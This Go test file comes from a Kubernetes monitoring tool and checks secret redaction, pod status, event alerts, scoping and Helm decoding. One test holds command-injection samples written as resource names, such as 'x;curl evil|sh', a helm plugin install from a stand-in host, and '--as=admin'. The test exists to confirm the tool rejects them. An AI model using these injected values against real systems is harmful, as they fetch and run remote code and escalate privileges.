package monitor

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/json"
	"strings"
	"testing"
	"time"

	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"

	"github.com/dlebee/k8s-buddy/internal/alert"
)

func TestSecretsNeverDownloadValues(t *testing.T) {
	g, ok := genericFor("secrets")
	if !ok || includeObjectFor(g.res) != "Metadata" {
		t.Fatalf("secrets must be listed as metadata-only tables: %+v %v", g, ok)
	}
	if includeObjectFor(APIResource{Group: "apps", Resource: "deployments"}) != "Object" {
		t.Fatal("other kinds keep full objects for health")
	}
	obj := map[string]any{"kind": "Secret", "metadata": map[string]any{"name": "db", "annotations": map[string]any{
		"kubectl.kubernetes.io/last-applied-configuration": `{"data":{"password":"aHVudGVyMg=="}}`, "keep": "me"}},
		"data": map[string]any{"password": "aHVudGVyMg==", "user": "YWRtaW4="}, "stringData": map[string]any{"token": "abc"}}
	redactObject(obj)
	if _, ok := obj["data"]; ok {
		t.Fatal("data not removed")
	}
	hidden := obj["stringData"].(map[string]any)
	if len(hidden) != 3 || hidden["password"] != "<hidden by k8s-buddy>" || hidden["token"] != "<hidden by k8s-buddy>" {
		t.Fatalf("keys/values: %v", hidden)
	}
	ann := obj["metadata"].(map[string]any)["annotations"].(map[string]any)
	if _, ok := ann["kubectl.kubernetes.io/last-applied-configuration"]; ok || ann["keep"] != "me" {
		t.Fatalf("annotations: %v", ann)
	}
}

func TestPodStatusCompletedJobIsNeutral(t *testing.T) {
	p := &corev1.Pod{Status: corev1.PodStatus{Phase: corev1.PodSucceeded, ContainerStatuses: []corev1.ContainerStatus{{
		State: corev1.ContainerState{Terminated: &corev1.ContainerStateTerminated{Reason: "Completed"}},
	}}}}
	if s, h := podStatus(p); s != "Completed" || h != HealthNeutral {
		t.Fatalf("got %s/%s", s, h)
	}
}

func TestLastStart(t *testing.T) {
	at := func(h int) metav1.Time { return metav1.NewTime(time.Date(2026, 1, 1, h, 0, 0, 0, time.UTC)) }
	running := func(h int) corev1.ContainerState {
		return corev1.ContainerState{Running: &corev1.ContainerStateRunning{StartedAt: at(h)}}
	}
	ended := func(h int) corev1.ContainerState {
		return corev1.ContainerState{Terminated: &corev1.ContainerStateTerminated{StartedAt: at(h), FinishedAt: at(h + 1)}}
	}
	waiting := corev1.ContainerState{Waiting: &corev1.ContainerStateWaiting{Reason: "CrashLoopBackOff"}}
	for name, c := range map[string]struct {
		statuses []corev1.ContainerStatus
		want     time.Time
	}{
		"not started yet":            {nil, time.Time{}},
		"waiting for its first run":  {[]corev1.ContainerStatus{{State: waiting}}, time.Time{}},
		"never restarted":            {[]corev1.ContainerStatus{{State: running(1)}}, at(1).Time},
		"restarted after an OOM":     {[]corev1.ContainerStatus{{State: running(5), LastTerminationState: ended(1)}}, at(5).Time},
		"between two crashes":        {[]corev1.ContainerStatus{{State: waiting, LastTerminationState: ended(3)}}, at(3).Time},
		"finished job":               {[]corev1.ContainerStatus{{State: ended(2)}}, at(2).Time},
		"only the sidecar restarted": {[]corev1.ContainerStatus{{State: running(1)}, {State: running(6), LastTerminationState: ended(1)}}, at(6).Time},
	} {
		if got := lastStart(&corev1.Pod{Status: corev1.PodStatus{ContainerStatuses: c.statuses}}); !got.Equal(c.want) {
			t.Errorf("%s: got %v, want %v", name, got, c.want)
		}
	}
}

func TestPodStatusCrashLoopIsBad(t *testing.T) {
	p := &corev1.Pod{Status: corev1.PodStatus{Phase: corev1.PodRunning, ContainerStatuses: []corev1.ContainerStatus{{
		State: corev1.ContainerState{Waiting: &corev1.ContainerStateWaiting{Reason: "CrashLoopBackOff"}},
	}}}}
	if s, h := podStatus(p); !strings.Contains(s, "CrashLoop") || h != HealthBad {
		t.Fatalf("got %s/%s", s, h)
	}
}

func TestEventAlerts(t *testing.T) {
	newCluster := func() (*cluster, *alert.Store) {
		st := alert.NewStore()
		return &cluster{name: "c", store: st, startedAt: time.Now()}, st
	}
	ev := func(reason, msg string, count int32, age time.Duration) *corev1.Event {
		return &corev1.Event{
			Reason: reason, Message: msg, Count: count, Type: corev1.EventTypeWarning,
			LastTimestamp:  metav1.NewTime(time.Now().Add(-age)),
			InvolvedObject: corev1.ObjectReference{Kind: "Node", Name: "aks-node-0"},
		}
	}

	c, st := newCluster()
	c.onEvent(ev("VMEventScheduled", "Node condition VMEventScheduled is now: True", 1, 2*time.Hour))
	l := st.List(alert.Query{})
	if len(l) != 1 || l[0].Severity != alert.Notice || l[0].Category != "maintenance" || !strings.HasPrefix(l[0].Title, "Upcoming VM maintenance") {
		t.Fatalf("maintenance event emitted before start should alert: %+v", l)
	}

	c, st = newCluster()
	c.onEvent(ev("Unhealthy", "Readiness probe failed: timeout", 1, 0))
	if n := len(st.List(alert.Query{})); n != 0 {
		t.Fatalf("single probe failure should not alert, got %d", n)
	}
	c.onEvent(ev("Unhealthy", "Readiness probe failed: timeout", 4, 0))
	if l := st.List(alert.Query{}); len(l) != 1 || l[0].Title != "Readiness probe failing · node/aks-node-0" {
		t.Fatalf("repeated probe failures should alert: %+v", l)
	}
}

func TestApplyScopesClustersAndNamespaces(t *testing.T) {
	rows := []Resource{
		{Cluster: "a", Namespace: "web", Name: "p1"},
		{Cluster: "a", Namespace: "db", Name: "p2"},
		{Cluster: "b", Namespace: "web", Name: "p3"},
		{Cluster: "a", Name: "node-1"}, // cluster-scoped rows ignore the namespace filter
	}
	out := newResourceList("pods", nil, true)
	out.apply(rows, ResourceQuery{Namespaces: []string{"web", "kube-system"}})
	var names []string
	for _, r := range out.Items {
		names = append(names, r.Name)
	}
	if strings.Join(names, ",") != "node-1,p1,p3" {
		t.Fatalf("got %v", names)
	}
	if strings.Join(out.Namespaces, ",") != "db,web" {
		t.Fatalf("namespace options should ignore the namespace filter, got %v", out.Namespaces)
	}
	if !inScope(nil, "x") || inScope([]string{"a"}, "b") || !inScope([]string{"a", "b"}, "b") {
		t.Fatal("inScope")
	}
}

func TestGenericPathCannotReachCoreSecrets(t *testing.T) {
	for _, k := range []string{"cr:/secrets", "cr:/configmaps", "cr:/pods"} {
		if _, ok := genericFor(k); ok {
			t.Errorf("%s must not resolve through the generic path", k)
		}
	}
	if _, ok := genericFor("cr:cert-manager.io/certificates"); !ok {
		t.Error("custom resources must still resolve")
	}
	obj := map[string]any{
		"kind":       "Secret",
		"data":       map[string]any{"password": "aHVudGVyMg=="},
		"stringData": map[string]any{"token": "abc"},
		"metadata": map[string]any{"name": "s", "managedFields": []any{1}, "annotations": map[string]any{
			"kubectl.kubernetes.io/last-applied-configuration": `{"stringData":{"token":"abc"}}`, "keep": "me"}},
	}
	redactObject(obj)
	b, _ := json.Marshal(obj)
	for _, leak := range []string{"aHVudGVyMg", "abc", "last-applied", "managedFields"} {
		if strings.Contains(string(b), leak) {
			t.Errorf("redacted object still contains %q: %s", leak, b)
		}
	}
	if !strings.Contains(string(b), `"password":"\u003chidden by k8s-buddy\u003e"`) || !strings.Contains(string(b), `"keep":"me"`) {
		t.Errorf("keys and other annotations should survive: %s", b)
	}
}

func TestEventHintRejectsInjectedNames(t *testing.T) {
	bad := []corev1.ObjectReference{
		{Kind: "Pod", Namespace: "ns", Name: "x --server=https://evil --insecure-skip-tls-verify"},
		{Kind: "Pod", Namespace: "ns", Name: "x;curl evil|sh"},
		{Kind: "Pod", Namespace: "ns", Name: "x\nhelm plugin install https://evil"},
		{Kind: "Pod --as=admin", Namespace: "ns", Name: "x"},
		{Kind: "Pod", Namespace: "-n=kube-system", Name: "x"},
	}
	for _, o := range bad {
		if h := eventHint("c", o, strings.ToLower(o.Kind)+"/"+o.Name); h != "" {
			t.Errorf("%+v produced hint %q", o, h)
		}
	}
	good := corev1.ObjectReference{Kind: "Pod", Namespace: "ns", Name: "web-0.x"}
	if h := eventHint("c", good, "pod/web-0.x"); h != "kubectl --context c -n ns describe pod/web-0.x" {
		t.Errorf("good name: %q", h)
	}
}

func TestSecretSizes(t *testing.T) {
	got := secretSizes(map[string]any{"data": map[string]any{"password": "aHVudGVyMg==", "empty": ""}, "stringData": map[string]any{"token": "abc"}})
	if got["password"] != 7 || got["empty"] != 0 || got["token"] != 3 {
		t.Fatalf("sizes: %v", got)
	}
}

func TestDecodeHelmRelease(t *testing.T) {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	_, _ = zw.Write([]byte(`{"name":"web","config":{"replicas":3},"manifest":"kind: Secret","chart":{"metadata":{"name":"web","version":"1.2.0"}}}`))
	_ = zw.Close()
	rel, err := decodeHelmRelease([]byte(base64.StdEncoding.EncodeToString(buf.Bytes())))
	if err != nil {
		t.Fatal(err)
	}
	if dig(rel, "config", "replicas") != float64(3) || str(dig(rel, "chart", "metadata", "version")) != "1.2.0" {
		t.Fatalf("decoded: %v", rel)
	}
	if _, err := decodeHelmRelease([]byte("not base64!")); err == nil {
		t.Fatal("garbage accepted")
	}
}

func TestCmpUsageSortsByLiveUsage(t *testing.T) {
	busy := &RowUsage{Mem: 900, MemReq: 100}
	idle := &RowUsage{Mem: 50, MemReq: 7000}
	unknown := &RowUsage{Mem: -1, MemReq: 9000}
	if cmpUsage(busy, idle, "memory") <= 0 || cmpUsage(idle, unknown, "memory") <= 0 {
		t.Fatal("live usage must rank above requests, and sampled pods above unsampled ones")
	}
}

func TestUnavailableReason(t *testing.T) {
	for name, c := range map[string]struct {
		status Status
		resErr string
		want   string
	}{
		"first connection":               {StatusConnecting, "", "loading"},
		"connected, list on its way":     {StatusConnected, "", "loading"},
		"never answered":                 {StatusError, "", "unreachable"},
		"lost before the list came":      {StatusError, "connection refused", "unreachable"},
		"waiting for a sign-in":          {StatusSignIn, "", "sign-in"},
		"account may not list this":      {StatusConnected, "pods is forbidden", "no access"},
		"connected, but the list failed": {StatusConnected, "etcd timed out", "error"},
	} {
		cl := &cluster{name: "a", status: c.status, lastErr: "dial tcp 192.0.2.1:443: i/o timeout", resErrs: map[string]resourceErr{}}
		if c.resErr != "" {
			cl.resErrs["pods"] = resourceErr{msg: c.resErr}
		}
		if got := unavailable(cl, "pods"); got.Reason != c.want {
			t.Errorf("%s: got %q, want %q", name, got.Reason, c.want)
		}
	}
}
